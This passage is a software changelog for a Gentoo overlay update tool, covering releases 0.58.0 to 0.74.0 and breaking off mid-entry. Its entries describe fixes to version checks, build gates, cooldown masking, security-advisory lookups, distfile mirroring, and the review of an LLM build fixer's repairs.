# Changelog

All notable changes to this project will be documented in this file.

The format is based on [Keep a Changelog](https://keepachangelog.com/en/1.1.0/),
and this project adheres to [Semantic Versioning](https://semver.org/spec/v2.0.0.html).

Releases 0.1.0 to 0.29.1 are in the [changelog archive](docs/changelog/0.1.0-0.29.1.md).

## [Unreleased]

## [0.74.0] - 2026-12-31

### Added

- The `crates` gate checks a release that ships no `Cargo.lock` but builds its crates
  with Meson (mesa): the ebuild's crates must be at the versions the release's
  `subprojects/*-rs.wrap` name. It used to be skipped on every bump.

### Changed

- `--check` drops the pending entry of a record with `hold = true`, unless it is the
  revision-only re-mirror a hold allows. Such an entry predates the hold and used to be
  reported by every `--apply all`.
- An overtaken mirror that the mirror guard covers is reported as such: users stay on our
  copy and miss ::gentoo's changes until it is redone. The report used to say that Portage
  picks ::gentoo's version.

### Fixed

- A held mirror that ::gentoo overtook by a revision only is validated by
  `--check --llm`. It was queued but left out of the plan, so `--apply` refused it as
  unproven every time and asked for the same check again (sys-libs/glibc 2.44-r9, a
  security update, 2026-12-31).
- Two packages that share a distfile upload it once. Applied together, media-libs/mesa
  and dev-util/mesa_clc both sent the same file.

## [0.73.1] - 2026-12-30

### Security

- `overlay compare` and the revive scan no longer send `GITHUB_TOKEN`/`GH_TOKEN` to a
  GitLab server when a `provider: gitlab` repository has no token of its own. If you
  configured such a repository, replace that GitHub token.

### Fixed

- A GitHub token that GitHub refuses (HTTP 401) no longer fails every lookup: the next
  one of the secrets chain is used, then none. A shell that exported `gh auth token`
  kept a copy that `gh` had since renewed, and it hid the valid token of the secrets
  file on 2026-12-30. `overlay compare` and the revive scan do the same when ::gentoo
  is read through the GitHub API.
- `--revive-list`, `--revive all` and `--check --revivable` no longer say "Nothing to
  revive" when lookups failed: they say how many packages were not looked up.
- A bump whose dependencies need a USE setting the build VM or container lacks says so,
  and that `--build-backend host` can prove it.

## [0.73.0] - 2026-12-29

### Added

- `--apply` publishes the files under `files/` that a proven bump uses and the overlay
  does not have yet, with the bytes the gates read. It still never overwrites one.

### Fixed

- An LLM repair of a patch another published ebuild uses is saved under a name of its
  own, and the original is put back. The fixer cannot create files, so it edited the
  shared patch in place, and the finished bump could not be published.
- An LLM repair that changes the ebuild gets a new Manifest before the build runs
  again. netdata 2.13.2 (2026-12-29) was repaired correctly and still failed, on an
  archive its old Manifest did not name.
- `--repair` resumes the fixer's session in the Claude directory that holds it. With
  `autoupdate.llm.kyomei` it looked in the operator's own and ended at once with "No
  conversation found". A session that is gone no longer stops the repair.
- The apply report no longer lists as kept the older versions of a `cooldown_with`
  group that the same run removed.

## [0.72.0] - 2026-12-28

### Added

- `mirror_distfile`: when GitLab serves a wrong archive for a commit (a zip under a
  `.tar.gz` name, another commit) or none, the archive is built from the project's
  git repository and is the one digested and uploaded. mesa and mesa_clc waited on
  2026-12-28 for a cache nobody here controls.
- A re-mirror puts our declared divergences back on ::gentoo's new ebuild, and not
  only `PYTHON_COMPAT`: vim and gvim, which also widen `USE_RUBY`, no longer need a
  person each time ::gentoo overtakes them. A divergence is declared by a comment of
  ours directly above it. It is still refused when ::gentoo changed the same lines or
  when a difference has no such comment.

### Changed

- Packages a host's circuit breaker refused are checked again in up to three rounds,
  after 32, 64 and 128 seconds, instead of one, and the revive scan does the same. On
  2026-12-28 one failing host cost a check 21 packages and the revive scan 37. A host
  that is down for good makes a run up to four minutes longer, once.
- The error of a refused request names why the host's last request failed, not only
  that the circuit breaker is open.
- Failures that share one refusing host are printed as one line, and the revive scan
  logs one line per cause instead of a single line with all of them.

## [0.71.0] - 2026-12-28

### Added

- A bump whose `CRATES` does not cover the release's `Cargo.lock` is fixed on its own:
  the staged ebuild is rewritten with `pycargoebuild`, licences included, and
  manifested again. Before, every such bump stopped for a person. Stale git
  dependencies and `-crates` tarballs still do, and so does a host without
  `pycargoebuild`.
- The `crates` gate also compares `RUST_MIN_VER` with the Rust the crates declare, and
  fails when it is too low: Portage accepted a compiler that cargo then refused. Five
  published ebuilds had that defect.

## [0.70.0] - 2026-12-27

### Added

- `mirror_distfile = true` in a registry record makes `--apply` upload the bump's
  source archive to the overlay's own host before it publishes the ebuild, and check
  the served bytes. It is for upstreams that serve one version with changing bytes: a
  GitLab snapshot of mesa stopped matching its Manifest and could not be fetched.
  A different file already on the host is never overwritten.

### Fixed

- `--repair` no longer offers to copy a changed file over one that another published
  ebuild uses. It says which ebuild uses it and asks for the file to be renamed;
  before, a yes gave the older version a patch made for the new one.
- Distfile and source directories that a run could not delete, because the machine
  crashed or the process was killed, are deleted by a later run once they are a day
  old. A directory whose run is still alive is never touched. A host crash had left
  twelve of them in `/var/tmp`.

## [0.69.0] - 2026-12-27

### Changed

- A bump whose gates pass only after an LLM repaired the ebuild is no longer READY.
  The check reports it HUMAN, says what the repair changed and which `diff` shows it,
  and keeps the proof. `--apply <package>` publishes it without another build;
  `--apply all` leaves it out and counts it on its own line, and `--revive` leaves it
  pending. A passing gate does not show that a repair is right: a repair of fontconfig
  2.19.0 added a `sed` that matched nothing, passed every gate and was published.
- The build fixer is told to rebase a patch that no longer applies instead of
  dropping it or replacing it with a `sed`, and to check that a `sed` matches the
  sources.

### Fixed

- `--apply` refuses a proven ebuild that uses a file under `files/` whose staged copy
  is not the published one. Only the ebuild and its Manifest are published, so a patch
  the fixer had rebased stayed behind and users got an ebuild whose patch does not
  apply, as with aflplusplus 5.05c. The refusal names the `cp` that publishes the
  file, or asks for a new name when a published ebuild may use the current copy.
- The build fixer reads the sources of a build that failed in a VM or container.
  They stayed inside it, so the fixer saw only the log and could not rebase a patch.

## [0.68.0] - 2026-12-27

### Changed

- A release line under the cooldown keeps two masked versions instead of one: the
  oldest, which matures, and the latest. Every bump used to replace the masked
  version and restart its days, so an upstream that releases often kept users
  waiting for up to 21 days, and what they then got could be hours old. A bump now
  replaces only the latest version. The oldest is released when its own 7 days are
  over and the latest takes its place with the date it was masked on, so no version
  is released by time before its own days, and a line's users wait less than twice
  the days for its next one. The limit of three times the days is gone, since a bump
  no longer restarts the wait of the oldest. A line that was about to reach that
  limit waits a few days longer, once: its masked version now completes its own
  days. The versions of a `cooldown_with` group are released in two sets: a maturing
  one that later bumps leave alone, and the latest one, whose versions they replace.
  What one run masks stays together, whatever the version numbers, and the block
  records it. A run that brings a member the maturing set lacks completes it, which
  makes the set wait for that member's days too. A set leaves as it was masked, also
  when a member lagged behind. `cooldown confirm` releases the set of the version
  named and the older one, and leaves a newer set waiting.
  The block keeps `format=1`: an existing one is read as it is. Its `first=` key no
  longer releases anything; it is now written only for a `cooldown_with` group, as the
  time its set was opened. bentoolkit 0.66 and 0.67 can read a block with two versions
  per line, but their `--apply` goes back to one.

### Fixed

- A version promoted without a mask (`--urgent`, a security advisory, the same
  version in ::gentoo) removes the older masked versions of its release line. They
  stayed masked, with their ebuilds, until their days were over although users
  already had the newer one. An advisory that releases a masked version lifts the
  older ones too. When only one member of a `cooldown_with` group is promoted that
  way, its older versions stay while a partner waits in the same set, and leave with
  it. Versions masked with `cooldown add`, which name no line, are matched to theirs
  through the registry.
- An advisory found after the fact releases only the oldest masked version that
  fixes it. A newer masked version of the line is compared with that one and keeps
  waiting unless it fixes something else.
- `--clean` keeps the newest version users can install even when it is above a
  version that is still masked. It kept only the one below the oldest masked
  version, so a bump committed without a mask, or a snapshot that had graduated,
  could be deleted. For a `cooldown_with` group it also keeps the newest version the
  members have installable in common: when they were released at different versions,
  it deleted the last pair users could install.
- `cooldown add` prints the release date of the version it masked, not that of an
  older masked version of the package.

## [0.67.0] - 2026-12-27

### Added

- `--check` warns when ::gentoo's package.mask hides an ebuild of the overlay. A
  master's masks apply to our ebuilds too, and nothing said so: ::gentoo's last
  rites of dev-python/seaborn made sys-apps/amd-debug-tools uninstallable, and its
  mask of virtual/dist-kernel 6.18.70 did the same to our kernel of that version
  (2026-12-26). The report names the versions and the mask line. A version the
  overlay unmasks, or masks by hand itself, is not reported. It is a warning: the
  exit code does not change.
- The security advisory lookup says when it has no answer. A record whose `url`
  leads to no advisories showed the same empty result as an upstream that has
  none, and 107 of the overlay's 583 active release records are such (2026-12-27).
  Held, retired and orphaned packages now show `security: no advisory source`, and
  the cooldown logs it. A GitHub advisory that names no fixed version was dropped:
  when its range covers the current version, the report now says `listed as
  affected, no fix known` with its id, and the cooldown warns. Neither releases a
  version from the cooldown. The JSON report gains `unfixed` and
  `no_advisory_source`.

### Fixed

- `--revivable`, `--revive-list` and `--revive` ignore ::gentoo's live ebuilds. A
  9999 ebuild counted as ::gentoo's newest version, so no upstream was ever newer:
  57 disabled records were never reported, among them net-vpn/openvpn, whose
  2.7.10 fixes three CVEs (2026-12-26). `--revive` now copies the newest release
  instead of the live ebuild.
- A bump that fetches nothing new is refused. app-containers/pods took its archive
  from a commit no record tracked and named it after the version, so six bumps in
  a row passed every gate and shipped the 2.4.0 source as 3.0.0 to 3.3.0
  (2026-12-26). When every distfile named for the new version has the bytes of one
  already published under another name, `--check --llm`, `--apply` and `--revive`
  stop and name both files. A bump whose main archive changes while an auxiliary
  one repeats, a revision, and a record with `track = "commit"` or `aux_var` are
  not affected.

## [0.66.0] - 2026-12-26

### Added

- `pin_url` and `pin_pattern`, for a held library whose commit is chosen by the
  package that uses it. Telegram pins tg_owt, tmath, tmarkdown, tinyasr and
  tinylid in its `prepare.py`, and every check reported their newer commits as
  updates although taking one is wrong. Such a record is now up to date while its
  ebuild holds the pinned commit, and is reported when the pin moves.

### Fixed

- The `container` and `vm` backends build a dependency from source when its binary
  package no longer fits. app-office/libreoffice waited because the binary
  dev-cpp/libcmis wanted a boost the environment could not provide (2026-12-26).
  Emerge names that binary package, and the install is tried again without it.
- A bump whose ebuild ::gentoo ships without KEYWORDS waits and says so, before
  anything is downloaded or a VM starts. ::gentoo holds a version back that way:
  sys-apps/coreutils 9.13 was reported as masked by a missing keyword after a VM
  had started for it (2026-12-26).

## [0.65.0] - 2026-12-26

### Changed

- Having a version installed no longer releases it from the cooldown. The host
  that runs the autoupdate links `.autoupdate/cooldown.unmask` and installs a bump
  the day it is masked, so its next `--apply` released that bump to every user of
  the overlay: on 2026-12-25, 15 versions left 16 hours after they were masked
  instead of after 7 days. A version now leaves by time, by an advisory, by the
  registry's `cooldown_days`, or by `bentoo overlay cooldown confirm`. Linking
  `cooldown.unmask` still gives a host every bump at once, and the `installed`
  column of `cooldown status` stays, as information.

### Removed

- The `--pkgdb-root` flag of `overlay cooldown sweep`, `set` and `unset`. It named
  the root whose installed packages released entries. `cooldown status` keeps its
  own.

### Fixed

- The `container` and `vm` backends prove a bump that needs something newer than
  their image. They knew the overlay only as it was when the image was made, so
  media-libs/vulkan-layers, which needs a vulkan-utility-libraries published ten
  days after the ISO, waited at every check (2026-12-25). When the image's trees
  do not resolve, this host's overlay takes the place of the image's copy for that
  candidate, and the proof record says so.
- The same backends prove a bump the overlay masks. dev-util/mdds 4.1.0 waited at
  every check because the overlay masks mdds 4 by hand (2026-12-25). The
  environment accepts the whole `package.mask` entry that masks the candidate, and
  the versions the cooldown holds.
- A bump that waits because an environment could not install its dependencies
  names the cause. The report stopped at emerge's heading (`The following USE
  changes are necessary to proceed:`) and left out the lines below it: the flag,
  the unmet REQUIRED_USE, the masked package.
- What Shidashi warns of while it starts a build VM is logged. A VM that comes up
  without the ISO's binary packages compiles every dependency, for hours, and
  nothing said so.
- A bump that needs a file only this overlay can make says so, before it downloads
  anything. dev-util/basedpyright 1.40.3 fetched its sources, failed on the
  `node_modules` archive we generate and upload, and was reported as "upstream has
  not published it yet; retry later" (2026-12-25). The check asks our own server
  first and names every file to upload.
- That question leaves no 404 in the CDN's cache. The check used to ask for the
  file by its public address, and the CDN then kept answering 404 after the
  upload, for a year or until someone purged it. When the server holds the file
  and only the CDN answers 404, the reason asks for the purge.

## [0.64.1] - 2026-12-24

### Fixed

- A masked version is released by installation only when the version installed is
  of its own release line. Any newer version of the package was enough, so on a
  host with net-libs/nodejs 26 a new 24 left the cooldown at the next `--apply`.
  app-office/libreoffice-l10n 26.8.4.1 left after two of its seven days, because
  27.2.0.1_pre of the testing line was installed (2026-12-24). 113 packages of the
  overlay are followed on more than one line. The `installed` column of
  `overlay cooldown status` answers the same question, and `overlay cooldown
  confirm` releases the older versions of the line it names, not of the package.
- A coupled bump is proved on the `container` and `vm` backends too. They install
  dependencies only from the trees they carry, and a `cooldown_with` partner that
  is a candidate of the same run is in none of them, so media-libs/mesa (built
  against dev-util/mesa_clc at the same version) waited at every check. Everything
  but the partner is installed now, the bump is proved up to `patches`, as on this
  host, and `--apply` publishes it only together with the partner. A partner needed
  only at run time (gui-libs/vte-common for gui-libs/vte) does not limit the
  depth. The manual said that a VM proves the deeper phases of such a bump; it
  does not.
- A container or VM that serves a second bump forgets the staged tree of the
  first. One that has built nothing is not replaced, and the first tree stayed in
  its `repos.conf`, so the second bump could take its dependencies from a version
  nobody has published.

## [0.64.0] - 2026-12-24

### Changed

- `--check --llm` takes a revision or patch bump on to `configure` when its
  ebuild patches a build file (`meson.build`, `CMakeLists.txt`, `configure.ac`
  and the like). It stopped at `patches`, which shows that a patch applies and
  never reads what it wrote: media-plugins/gst-plugins-opencv 1.28.10 was
  published with a `meson.build` that `configure` refuses (2026-12-12). 72 of the
  overlay's packages carry such a patch. Coupled bumps whose partner is not
  installed still stop at `patches`, `autoupdate.validate.packages` still decides
  for one package, and a proof taken at `patches` by an older release has to be
  taken again. The manual now says how the depth of a bump is chosen.
- A row of "Validation Results" answers for the depth the run asked for last, as
  the proof `--apply` reads does. One the reviewer took to `configure`, where this
  host could not run it, read READY and was then refused as unproven.

### Fixed

- `--apply all` publishes both slots of a package that share an archive. The
  first one published writes the archive's line in the Manifest they share, and
  the second was refused as "re-rolled upstream", with nothing after "validated
  as". net-libs/webkit-gtk 2.54.6 was published for slot 6 and left out for slot
  4.1 (2026-12-24).
- `--apply all` publishes two release lines of one package, such as
  net-libs/nodejs:24 and :26, one after the other. Both read, extended and wrote
  back the Manifest they share at once, so the archive line of one could be lost
  while the run reported both as published. A test that starts the two together
  lost a line about once in ten rounds.
- `overlay compare --clone` compares every package on the first run. Each lookup
  started its own `git clone` into the same directory and all but one failed, so
  a report of 40 packages had 10 as errors. One `git` runs now and every lookup
  waits for it. If it fails, the command says so once and exits 1, where it
  printed a row per package and exited 0; Ctrl+C stops it at once.
- A repository configured without a `url` is refused at once, naming the setting
  to fill in. `provider: git` tried to clone `https://github.com/.git`, once per
  package, and `github` and `gitlab` reported that ::gentoo carried none of them.
- `overlay compare` no longer asks to rebase a copy kept for users of stable
  keywords because ::gentoo is ahead in ~arch. When the `patched` text says "for
  users of stable keywords", the verdict is `keep` for as long as ::gentoo's best
  stable version in the same SLOT is below ours, and compare says when that ends.
  dev-libs/libical 3.0.20-r3, a CVE backport next to ::gentoo's ~arch 4.0.9, was
  listed under Needs Rebase.
- `provider: github` accepts the full address (`https://github.com/org/repo`), as
  `config.example.yaml` says. Every package came out as absent from the
  repository.

## [0.63.0] - 2026-12-23

### Added

- `overlay autoupdate --check` and `overlay compare` report **stale** mirrors:
  copies of the very version ::gentoo carries, whose ebuild ::gentoo edited
  after we copied it. Comparing versions called eight of them up to date, among
  them llvm-core/llvm-23.1.8 without the patchset ::gentoo had added
  (2026-12-23).
- The `patches` gate also tries the patches this host's USE leaves out. After a
  build that passed on the host backend, `src_prepare` runs again with the USE
  that selects them; one that no longer applies fails the gate, naming the
  flags. sci-libs/vtk 9.7.2 was published with five patches upstream had already
  merged, so it stopped in `src_prepare` for whoever set `USE=gdal` or
  `USE="cuda vtkm"`.
- `--clean` deletes with each ebuild the `files/` entries only that ebuild used,
  and names them in the plan and in the report. Sweeps had left 27 unused
  patches in the overlay.
- The LLM build fixer can read what the failed build left unpacked (host
  backend): rejected hunks, `config.log`, the sources a patch was cut against.
  The one sent to repair net-wireless/mt7927-dkms 2.19 was refused the `.rej`
  file that held the answer (2026-12-23).

### Changed

- The registry and manifest fixers reach more upstream pages: the domain one
  label above each upstream host and its `www.`, `api.github.com` and
  `raw.githubusercontent.com`, and, for the registry fixer, the hosts of the
  ebuild's `HOMEPAGE` and `SRC_URI`. Both are told which hosts those are. The one
  repairing app-emulation/qemu-guest-agent was refused `www.qemu.org`, where the
  moved download page is linked, and gave up (2026-12-23). `SECURITY.md` has the
  full list.

### Fixed

- A distfile that is not the one its address names is no longer digested and
  published. `gitlab.freedesktop.org` answered the address of media-libs/mesa's
  commit with the archive of another ref, and asked for a `.tar.gz` it can send
  a bzip2; users who later fetched the right file would have failed on the
  digest. The bump is now WAIT, naming the file (mesa and mesa_clc
  27.0.0_pre20261222).
- A bump whose distfile host does not answer is WAIT and the LLM manifest fixer
  is not called. With `gitlab.kitware.com` down, it had rewritten the correct
  `SRC_URI` of sci-libs/vtk 9.7.3 (2026-12-23).
- A registry fix that edited nothing is reported as such and counted as skipped.
  The run used to ask "Keep the edit anyway?" over an untouched `packages.toml`,
  and a `y` counted as "1 fixed" (app-emulation/qemu-guest-agent, 2026-12-23).
- A registry record repaired during `--check` counts as checked in that run. The
  report still said "could not be checked" under the line announcing the repair,
  the exit code was still 2, and the bump the repair revealed waited for the next
  `--check --llm` (app-emulation/qemu-guest-agent, 2026-12-23).
- A build that dies before `src_prepare` says what killed it: the `die` message,
  the archive `tar` could not open, the unmet `REQUIRED_USE`, or the sandbox's
  own refusal. The reason used to be only that the build had stopped early.
- The excerpt shown for a patch that does not apply holds the hunk that failed.
  The lines of the patches that did apply used to push it out.
- The "invoking the LLM build fixer" line names the gate that failed. It named
  the deepest one asked for: "the configure gate failed" for a patch of
  mt7927-dkms 2.19 that did not apply.
- The option gate finds the archive of a version with a bare Gentoo suffix:
  app-office/libreoffice 27.2.0.1_pre is built from `libreoffice-27.2.0.1.tar.xz`,
  and the gate was SKIPPED. A reason that lists distfiles names six and counts
  the rest, instead of printing the 180 of libreoffice-l10n.
- The host build gates work when `DISTDIR` is a symbolic link; `bwrap` refuses to
  mount over one, and every build died before its first phase.
- `overlay compare` no longer calls a version ahead of ::gentoo "still shaped as
  a mirror" because its ebuild sets KEYWORDS in more than one branch. It judges
  the value Portage computed, from the md5-cache; app-accessibility/espeak-ng was
  already `~amd64` (2026-12-23).
- The Chinese "still failing after fix" line had the package and the model the
  wrong way round, and the help of `overlay autoupdate` in Portuguese, `overlay
  manifest` in Spanish and `notice` in Russian repeated half sentences.

## [0.62.1] - 2026-12-22

### Fixed

- `overlay autoupdate --apply` no longer uploads a retained vendor tarball
  again when its URL already serves the bytes the Manifest digests. With an
  `upload_command` set, the retry after an upload that succeeded (and a
  promotion that did not) ran the upload a second time, and failed once the
  uploader's credentials had expired (proton-mail-bridge 3.27.3, 2026-12-21).
- `overlay autoupdate` no longer makes the distfiles CDN cache a 404 for a
  vendor tarball before it is uploaded. The `--check` probe and the `--apply`
  check for a manual upload asked the bare URL, which Cloudflare then answered
  with a cached 404 for a year, so even a successful upload needed a manual
  purge (proton-mail-bridge 3.27.3, 2026-12-21). Those requests now carry a
  fresh query string; the bare URL is asked only once the origin serves the
  tarball.
- A bump to a version ::gentoo does not carry now rewrites `KEYWORDS` to
  `~amd64` even when the old version was not a ::gentoo one either. Copies
  already ahead of ::gentoo kept ::gentoo's keywords bump after bump; `overlay
  compare` listed 204 such versions, among them stable keywords on
  `app-arch/rpm-6.1.1`.
- The host build gates no longer die in `pkg_pretend` for packages that
  inherit `mount-boot` (sys-apps/memtest86+): the eclass checked the host's
  `/boot`, which the sandbox mounts read-only. The sandbox now sets
  `DONT_MOUNT_BOOT=1`; the gates never merge, so `/boot` is never written.

## [0.62.0] - 2026-12-21

### Added

- `overlay autoupdate --check`, `--revivable`, `--revive-list` and `--revive all`
  name the security advisories (`security: fixes CVE-…`) that an update nobody
  queued would fix: a held record, or a retired package whose upstream is ahead
  of ::gentoo. docker 29.10.2, a security release, was listed only as "upstream
  ahead". The JSON report gains `fixes` per package.
- `overlay compare` names the copies whose own exit condition is met
  (`exit-condition-met`): the registry's `patched` text says "remove the copy
  once ::gentoo ships >=X" and ::gentoo now does. Five such copies stayed in
  the overlay unnoticed, listed as plain `keep`. The verdict is unchanged.

### Changed

- `--check` asks `download.gnome.org`, `pypi.org` and `registry.npmjs.org` twice
  a second instead of once every 6 seconds. GNOME's 60 packages alone made a full
  check last over 6 minutes; it now takes about a minute and a half.
- A release that ships no `Cargo.lock` (mesa) is logged at INFO, not WARN, when
  the crates check skips it.

### Fixed

- The security advisory lookup sent its GitHub requests without the configured
  token, so a run shared the anonymous 60 requests per hour and masked versions
  stayed unchecked with `HTTP 403`. Every request to the GitHub API now carries
  the token.
- `--revive-list` took over 8 minutes: it looked packages up one at a time, and
  75 of them waited 6 seconds each for `invent.kde.org`. The scan now runs in
  parallel (`--concurrency`), and that host is asked twice a second, within the
  limit it announces.
- `--revive-list` and `--revive all` interrupted part way said "Nothing to
  revive". They now report the interruption and exit 1.

## [0.61.0] - 2026-12-20

### Added

- **An advisory published after a version was masked releases it.** The lookup
  ran only when the version was promoted, and upstreams often publish the
  advisory days later: zed-bin 1.33.0 waited out its cooldown with the fix for
  CVE-2026-44464 in it. `--apply` now asks again, at its start, for every
  version already masked.
- **`overlay pull --autostash`.** Sets uncommitted changes aside during a
  fast-forward, `--merge` or `--rebase` and puts them back. Changes that
  conflict with what was pulled stay in `git stash`, and the command says so.

### Changed

- **`--apply all --clean` also removes the versions the cooldown was holding
  back.** Once a mask was lifted, nothing claimed the older ebuild and no bump
  visited the package again, so the leftovers piled up until a separate
  `--clean`.
- **`overlay pull` fast-forwards over uncommitted changes.** It refused any
  dirty tree. Now only a changed file the new commits also write stops it, and
  the error names that file. `--merge` and `--rebase` still need a clean tree.

### Fixed

- **A patch that no longer applies is FAILED instead of WAIT.** On a host
  without the bump's build dependencies no phase ran, so a broken patch read as
  "install these packages" (gbinder 1.1.57). The check now
  runs up to `patches` before declining.
- **A failed dependency install in the container or VM names its cause.** The
  error quoted the last lines of emerge's output, which after a slot conflict
  are the rebuild list and the news reminder. It now quotes the lines that say
  why, and names the file holding the whole output.

## [0.60.1] - 2026-12-19

### Added

- **A bump that another overlay package refuses waits.** sci-ml/onnx 1.24.0
  was READY while sci-libs/onnxruntime 1.32.0 needs `<sci-ml/onnx-1.24`, so
  publishing it would have left the two uninstallable together. The check now
  reads the unconditional `<` and `<=` bounds of the newest ebuild of every
  other package from the overlay's md5-cache and reports WAIT, naming the
  package and the bound.
- **Brave releases skip the cooldown when their Chromium fixes a CVE.** Brave's
  notes name a Chromium version and no CVE, so 1.101.67 was masked with 16
  fixes in it. The lookup now compares the Chromium of both releases against
  the Chrome Releases blog.

### Fixed

- **The install proof no longer fails on every package that uses `dobin`.**
  `dobin` gives the file to root, and the build sandbox maps only the invoking
  user, so localai, shfmt, snowflake and bentoolkit itself failed with "cannot
  change ownership ... Invalid argument" after compiling. Installed files now
  belong to the invoking user inside the proof, whose image is thrown away.
- **`--revive` bumps an ebuild whose `aux_var` is unquoted.** ::gentoo writes
  `RUNC_COMMIT=<sha>`, and the revive of runc 1.6.1 (CVE-2026-151720) failed
  saying the variable was not there.
- **A revive that fails leaves the overlay as it was.** It used to keep the
  seeded ::gentoo ebuild, without a Manifest, and the re-enabled record. A
  revive that succeeds now removes that base too: the new Manifest has no
  digest for it.
- **Large GitHub projects get their release notes read.** The answer was cut at
  4 MiB and then failed as malformed JSON (codex, sherpa-onnx, watchexec,
  crush, brave). The release is now asked for by its tag, and an answer over
  the new 32 MiB limit is reported as that.
- **A GitLab project with releases turned off no longer warns on every run.**
  wine-staging answers 403 there; its tag message is read instead.

## [0.60.0] - 2026-12-18

### Added

- **A Rust bump with a stale crate list is no longer published.** An apply
  copies `CRATES` and `GIT_CRATES` from the previous release, and the default
  depth, `configure`, does not notice: cargo then failed offline on the user's
  machine (codex 0.178.0 and 0.179.0, rustdesk 1.5.4, ast-grep 0.51.4,
  watchexec 2.9.1, ai-memory 3.7.4). The new `crates` gate compares the staged
  ebuild, and its `-crates` tarball if it has one, with the release's
  `Cargo.lock`, and fails the bump naming each crate to change. A release with
  no readable `Cargo.lock` is reported as not checked and goes on.

## [0.59.0] - 2026-12-18

### Added

- **More security fixes skip the cooldown automatically.** The advisory lookup
  also reads the vendor pages of PHP, Wireshark, Chrome (for chromium), Mozilla
  (for LibreWolf) and GStreamer, whose records point at urls it did not read.
- **`--lint` reports a gitweb.gentoo.org probe with no fallback.** gitweb
  answered 502 on 2026-12-13 and 2026-12-14, and every enabled record that
  probed only it became a check ERROR (catalyst, then java-config). The new
  `gitweb-without-fallback` rule names each such record; it offers no
  `--fix`, because the GitHub mirror's tag names differ per repository and
  the pattern has to be measured.
- **A check that falls back logs a WARN.** When the primary `url` fails and
  the `fallback_url` answers, the run logs `version check: primary url
  failed, fallback_url answered` with both URLs, the version and the
  primary's error (never a header). The check used to stay silent, so a
  primary that died for good hid behind a green row.

### Fixed

- **A missing runtime dependency no longer blocks a build proof.** The
  host's dependency resolve declined every build gate when only an `RDEPEND`
  was absent (net-vpn/obscura on acct-group/obscura, app-mobilephone/scrcpy on
  android-tools, dev-vcs/gitkraken on trash-cli, 2026-12-15). A second
  `emerge -p --onlydeps --onlydeps-with-rdeps=n` now separates build from
  runtime dependencies; only build ones decline a gate, and the skip names the
  runtime ones separately.
  0.58.0 stopped the block by asking for build dependencies alone, which also
  hid a runtime dependency on another unpublished candidate of the same run.
- **`--apply all` no longer queues held records.** A record with
  `hold = true` was shown as a failed (`✗ … held`) row and counted in the
  live region's `N/N`. It is now left out of the batch; the summary still
  reports it under `Held`.
- **`overlay compare` no longer contradicts itself about content review.**
  The note "Content review not requested for N comparison(s) … runs unless
  --no-review is passed" now says the N comparisons were not sent to review
  because it reads only undeclared differences, and nothing is sent under
  `--no-review` or without the claude CLI.
- **`overlay add --autoupdate` stages what `--clean` and `--cooldown` wrote.**
  A standalone `--clean` recorded nothing, so its deletions stayed unstaged
  and the apply after it saw those directories as dirty and refused its own
  Manifests (`dirty-before-apply`); the cooldown block
  (`profiles/package.mask`, `.autoupdate/cooldown.unmask`) was outside every
  recorded scope, and the cooldown release at the start of an apply ran before
  the record began. The sweep is now recorded per swept directory, the block's
  files belong to every package's scope, and the record begins before the
  cooldown release.
- **A python3_15 mirror bumped past ::gentoo gets its template prose
  rewritten.** The apply added the KEYWORDS divergence tag but left the
  "Mirrored from ::gentoo only to add python3_15" header and the record's
  `patched` text, then warned about them (dev-libs/libinput 1.32.0 → 1.33.0).
  When either is exactly the overlay's template it is now rewritten to the
  "Based on ::gentoo's <old> ebuild, bumped ahead of ::gentoo to <new>" form;
  hand-written text still gets the warning.
- **`hold = true` no longer blocks a revision-only re-mirror.** sys-libs/glibc
  is held because a PV bump cannot follow ::gentoo's patchset, and when
  ::gentoo moved 2.44-r6 to -r7 the overtaken mirror was reported
  `refused="hold = true"`. A re-mirror copies ::gentoo's own ebuild, so when
  ::gentoo overtakes a held mirror by a revision only it is queued and applied
  like any other; a version overtake stays held.
- **The mirror guard no longer warns about a sibling SLOT's line its own bump
  moves.** `--apply all` of net-libs/webkit-gtk:4.1 warned that the `:6`
  guard line was stale, and the `:6` apply moved it a moment later. A line
  whose only fault is a bound below our mirror in another SLOT is left to that
  SLOT's publish; a line nobody else fixes is still reported, and `--lint`
  sees every one.
- **A failed manifest step writes its error once per row.** The validation
  table showed the whole download transcript twice for
  net-im/telegram-desktop-bin 7.5.3, once under `patches` and again under
  `options`; the build gates now point at the `options` gate instead.
- **`--apply` counts a kept `--repair` session apart from failures.** A bump
  whose staged tree holds a repair session is refused on purpose; its row now
  says "Repair pending" with the `--repair` command, and the summary gives it
  its own line instead of "Failed" (app-mobilephone/scrcpy 5.1).
- **A child's cursor movement no longer erases what was printed before the
  live region.** A build or fetch whose output redraws itself with a cursor-up
  sequence (`ESC [ n A`, used by multi-line progress bars) moved the cursor up
  inside the region, and the next redraw started above it: the 2026-12-14
  `--check --llm` lost the last lines of its validation plan and its
  confirmation prompt. Text entering the region (tail and live lines, logs,
  stages, summaries) keeps its colours and loses every other terminal
  control; a tab becomes one space.
- **"Re-validating the repair" is translated.** It was the one live-region
  title passed to the reporter without `i18n.T`.
- **The mirror sweep finds records keyed by series.** An overtaken mirror
  whose record is `atom@label` with a `series` (the LLVM records,
  `llvm-core/clang@23`) was reported as having no registry record, with
  "re-mirror it by hand"; the record and its `hold = true` were hidden. The
  lookup is now the per-slot key, then the `@label` record whose series
  matches our version, then the bare atom. `patched` texts of `@label`
  records also count when deciding whether a copy is a declared mirror.
- **A `_pN` version matches an upstream `-N` archive.** The options gate
  declined `librewolf-162.0.1-1.source.tar.gz` as "not version
  162.0.1_p1" and skipped the build-declaration review; `_pN` is now also
  spelled `-N`.

### Changed

- **Dependencies updated.** `antchfx/htmlquery` v1.3.7 → v1.4.0,
  `antchfx/xpath` v1.3.9 → v1.4.1, `charmbracelet/x/ansi` v0.12.0 → v0.12.1,
  `chromedp/cdproto` v0.161.8 → v0.162.2 (linked only into the
  `chromedp`-tagged build) and the test-only `teatest`.
- **A missing acct-group/acct-user no longer stops the build gates below
  `install`.** Such a package only creates a system account, which no phase
  before `src_install` reads, so net-vpn/obscura waited on every run for
  `acct-group/obscura-0` although its configure phase never looks the group
  up. At depth `install` the account is still required.

## [0.58.0] - 2026-12-18

### Added

- **Security fixes skip the cooldown automatically.** `--apply` looks up, before
  masking a version, whether it fixes a published CVE/GHSA — GitHub repository
  advisories and release notes, GitLab release notes, GNOME `.news` files, OSV
  for PyPI/npm/crates.io — and promotes one that does unmasked, naming the ids
  in the log and the Cooldown summary. A failed lookup masks as before.
  `BENTOO_ADVISORY_LOOKUP=off` disables it; `--urgent` stays the manual path.

- **`vendor_subdir` registry field.** A Go module whose `go.mod` is below the
